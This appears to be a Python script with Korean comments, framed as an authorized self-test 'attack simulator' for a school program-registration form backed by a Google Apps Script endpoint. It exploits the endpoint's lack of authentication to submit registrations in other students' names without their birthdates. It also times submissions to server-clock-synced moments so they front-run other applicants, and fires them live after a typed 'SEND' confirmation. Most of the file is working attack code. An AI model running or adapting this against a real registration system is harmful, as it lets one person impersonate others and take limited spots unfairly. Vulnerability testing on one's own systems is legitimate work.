"""
6_attack_sim.py - 공격자 관점 신청 시뮬레이터 (인가된 자가 테스트 전용)
====================================================================
대상: 본인 소유 시스템. 22:00 초기화 예정. 목적=취약점 검증 후 수정.

기능:
  - 반/번호/이름/생일/신청과목 입력
  - 엔터  = 큐 전체 발사
  - 1     = 다른 사람 추가 (여러 명 큐잉) 후 엔터 시 같이 발사
  - --at  = 지정 시각(서버시계 동기)에 자동 발사 (front-run 데모)

★안전 기본값: DRY-RUN(전송 안 함). 실제 POST는 --live + 확인 입력 필요.★

발견: 엔드포인트 POST엔 생일/해시/로그인 불필요. payload는
      {cls,num,name,programId,programName} 뿐 → 남 명의 추가도 생일 없이 가능.

사용:
  python3 6_attack_sim.py                 # 드라이런(전송X)
  python3 6_attack_sim.py --live          # 실제 전송(확인 필요)
  python3 6_attack_sim.py --at 23:00:00   # 23:00 정각 자동 발사(서버시계)
  python3 6_attack_sim.py --live --at 23:00:00
"""
import sys
import json
import time
import argparse
import datetime
import urllib.request
from common import fetch, extract_client_data, TARGET


def server_now():
    """구글(=doPost가 보는) 서버 시각. HTTP Date 헤더, 초 단위."""
    _, _, html = fetch(TARGET)
    url = extract_client_data(html)["script_url"]
    req = urllib.request.Request(url, headers={"User-Agent": "t"})
    r = urllib.request.urlopen(req, timeout=20)
    d = r.headers.get("Date")
    # 'Wed, 17 Jun 2026 09:49:50 GMT' -> aware datetime(UTC)
    dt = datetime.datetime.strptime(d, "%a, %d %b %Y %H:%M:%S GMT")
    return dt.replace(tzinfo=datetime.timezone.utc)


def load_programs(html):
    import re
    out = {}
    for m in re.finditer(r"\{id:(\d+),name:'([^']*)'", html):
        out[int(m.group(1))] = m.group(2)
    return out


def collect(programs):
    """큐 입력 루프. 엔터=발사, 1=다음 사람 추가."""
    queue = []
    while True:
        print(f"\n--- {len(queue)+1}번째 대상 입력 ---")
        cls = input("반: ").strip()
        num = input("번호: ").strip()
        name = input("이름: ").strip()
        dob = input("생년월일(8자리, 모르면 엔터-전송엔 불필요): ").strip()
        print("신청 가능 과목:")
        for pid, pn in programs.items():
            print(f"  {pid}. {pn}")
        pid = input("신청 과목 번호: ").strip()
        try:
            pid = int(pid)
        except ValueError:
            print("과목 번호 오류, 이 항목 건너뜀.")
            continue
        queue.append({
            "cls": cls, "num": num, "name": name,
            "programId": pid, "programName": programs.get(pid, ""),
            "_dob": dob,
        })
        print(f"큐에 추가됨 (현재 {len(queue)}명).")
        choice = input("엔터=지금 발사 / 1=다른 사람 추가: ").strip()
        if choice != "1":
            break
    return queue


def build_payload(item):
    # 소스의 postToSheets(...)와 동일 구조. _dob 는 전송 안 함.
    return {k: item[k] for k in ("cls", "num", "name", "programId", "programName")}


def send_live(url, payload):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(
        url, data=body, method="POST",
        headers={"Content-Type": "text/plain", "User-Agent": "t"},
    )
    try:
        r = urllib.request.urlopen(req, timeout=30)
        return r.status, r.read().decode("utf-8", "replace")[:120]
    except Exception as e:
        return "ERR", str(e)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--live", action="store_true", help="실제 전송(기본은 드라이런)")
    ap.add_argument("--at", help="발사 시각 HH:MM:SS (KST, 서버시계 동기 대기)")
    a = ap.parse_args()

    _, _, html = fetch(TARGET)
    url = extract_client_data(html)["script_url"]
    programs = load_programs(html)

    mode = "★LIVE 전송★" if a.live else "DRY-RUN(전송 안 함)"
    print("=" * 60)
    print(f"공격 시뮬레이터 | 모드: {mode}")
    print(f"엔드포인트: {url}")
    print("=" * 60)

    queue = collect(programs)
    if not queue:
        print("큐 비어있음. 종료.")
        return

    print(f"\n발사 대기 {len(queue)}명:")
    for it in queue:
        p = build_payload(it)
        print("  payload:", json.dumps(p, ensure_ascii=False))

    # 타이밍(front-run 데모) + 카운트다운
    if a.at:
        kst = datetime.timezone(datetime.timedelta(hours=9))
        snow = server_now().astimezone(kst)            # 서버시각 1회 동기
        offset = snow - datetime.datetime.now(kst)     # 로컬시계 보정값
        parts = [int(x) for x in a.at.split(":")]
        target = snow.replace(
            hour=parts[0], minute=parts[1],
            second=parts[2] if len(parts) > 2 else 0, microsecond=0,
        )
        if target < snow:
            target += datetime.timedelta(days=1)
        print(f"\n서버시각 {snow:%H:%M:%S} → 목표 {target:%H:%M:%S}")
        print("대기 중... (Ctrl+C 취소)")

        last_sync = time.monotonic()
        try:
            while True:
                now = datetime.datetime.now(kst) + offset   # 보정된 현재 서버시각
                rem = (target - now).total_seconds()
                if rem <= 0:
                    break
                h = int(rem // 3600); m = int((rem % 3600) // 60); s = int(rem % 60)
                sys.stdout.write(
                    f"\r  ⏳ 발사까지 {h:02d}:{m:02d}:{s:02d} 남음  "
                    f"(서버 {now:%H:%M:%S} / 큐 {len(queue)}명)   "
                )
                sys.stdout.flush()
                # 1분마다 서버시계 재동기(드리프트 보정), 막판 5초는 동기 안 함
                if rem > 5 and time.monotonic() - last_sync > 60:
                    try:
                        offset = server_now().astimezone(kst) - datetime.datetime.now(kst)
                        last_sync = time.monotonic()
                    except Exception:
                        pass
                time.sleep(0.1 if rem < 30 else 0.5)
        except KeyboardInterrupt:
            print("\n취소됨.")
            return
        print("\n  🚀 발사 시각 도달.")

    if not a.live:
        print("\n[DRY-RUN] 전송하지 않음. --live 로 실제 전송 가능.")
        print("(이 출력 = 라이브에서 실제 들어갈 행. 검증용.)")
        return

    # 실제 전송: 확인 게이트
    print("\n⚠ LIVE 전송 직전. 본인 소유 시스템 + 22:00 초기화 예정 확인.")
    if input('전송하려면 "SEND" 입력: ').strip() != "SEND":
        print("취소됨.")
        return
    for it in queue:
        p = build_payload(it)
        st, resp = send_live(url, p)
        print(f"  -> {it['cls']}-{it['num']} {it['name']} 과목{it['programId']}: {st} {resp}")
    print("발사 완료. 시트 확인.")


if __name__ == "__main__":
    main()
